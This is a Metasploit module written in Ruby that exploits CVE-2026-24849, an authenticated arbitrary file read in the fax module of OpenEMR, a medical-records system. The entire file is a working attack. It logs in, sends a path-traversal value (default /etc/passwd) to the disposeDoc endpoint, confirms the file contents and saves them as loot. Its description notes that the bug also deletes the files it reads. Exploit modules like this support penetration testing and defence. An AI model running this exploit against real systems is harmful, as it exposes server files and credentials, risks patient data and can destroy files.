##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4 Authenticated Arbitrary File Read',
        'Description' => %q{
          Authenticated arbitrary file read (path traversal, CWE-22) in the Fax/SMS
          (EtherFax) module of OpenEMR prior to 7.0.4 (CVE-2026-24849).
          EtherFaxActions::disposeDoc() takes the caller-supplied 'file_path' request
          parameter, checks file_exists(), and passes it straight to readfile() with no
          path canonicalization, allow-listing, or authorization check beyond holding a
          valid session. Any authenticated user can read arbitrary server-side files as
          the web-server user. Note that disposeDoc() unlinks the file after reading, so
          target root-owned files whose parent directory is not web-writable.
        },
        'Author' => [
          'doany1',            # original PoC author (GitHub: doany1/CVE-2026-24849)
          'Rezwanul Haque',    # config / analysis
          'AMENDER'            # module amender
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24849']
        ],
        'DisclosureDate' => 'Jan 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('TARGETFILE', [true, 'Absolute path of the file to read on the target', '/etc/passwd'])
      ]
    )
  end

  # Seed a PHP session, then perform the OpenEMR login and finalize the two-phase
  # token_main redirect. Returns the authenticated cookie string, or nil on failure.
  def authenticate
    site = datastore['SITE']

    # Phase 0: GET the login screen to seed a PHP session id.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('No response seeding the PHP session')
      return nil
    end

    cookies = res.get_cookies
    if cookies.nil? || cookies.empty?
      print_error('Did not receive a session cookie from the login screen')
      return nil
    end

    # Phase 1: POST credentials. OpenEMR 302s to main.php?token_main=... on success.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'].to_s,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to the login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Detect authentication failure by content, never by status code.
    if location =~ %r{login_screen\.php} || location =~ /error=1/ ||
       body =~ %r{login_screen\.php} || body =~ /error=1/
      print_error('Authentication failed (bad credentials or site)')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP response during login (#{res.code})")
      return nil
    end

    # Session id rotates after login; refresh cookies if the server set any.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Phase 2: finalize the session by fetching main.php?token_main=...
    unless location =~ /token_main/
      print_error('Login did not return the expected token_main redirect')
      return nil
    end

    token_uri = location
    if token_uri =~ %r{^https?://}i
      # Strip scheme/host to make a path-relative request.
      token_uri = token_uri.sub(%r{^https?://[^/]+}i, '')
    end
    token_uri = "/#{token_uri}" unless token_uri.start_with?('/')

    fin = send_request_cgi(
      'method' => 'GET',
      'uri' => token_uri,
      'cookie' => cookies
    )

    unless fin
      print_error('No response finalizing the authenticated session')
      return nil
    end

    new_cookies = fin.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    cookies
  end

  def run
    cookies = authenticate
    return unless cookies

    print_good('Authenticated to OpenEMR')

    site = datastore['SITE']
    target_file = datastore['TARGETFILE']

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(
        target_uri.path, 'interface', 'modules', 'custom_modules',
        'oe-module-faxsms', 'index.php'
      ),
      'cookie' => cookies,
      'vars_get' => {
        'site' => site,
        'type' => 'fax',
        '_ACTION_COMMAND' => 'disposeDocument',
        'file_path' => target_file,
        'action' => 'download'
      }
    )

    unless res
      print_error('No response from the fax module endpoint')
      return
    end

    body = res.body.to_s

    # Treat session/site errors as failure regardless of status code.
    fail_markers = [
      'login_screen.php?error=1',
      'login_screen.php',
      'Problem with download',
      'Site ID is missing',
      'session timeout'
    ]
    fail_markers.each do |marker|
      if body.include?(marker)
        print_error("Exploit failed: response contained '#{marker}'")
        return
      end
    end

    # Confirm only on the real evidence from the disclosed file.
    unless body.include?('root:x:0:0')
      print_error('Exploit failed: expected file contents not found in response')
      return
    end

    print_good("Arbitrary file read succeeded for #{target_file}:")
    print_line(body)

    store_path = store_loot(
      'openemr.file_read',
      'text/plain',
      datastore['RHOST'],
      body,
      ::File.basename(target_file),
      "OpenEMR CVE-2026-24849 arbitrary file read: #{target_file}"
    )
    print_good("File contents stored in #{store_path}")
  end
end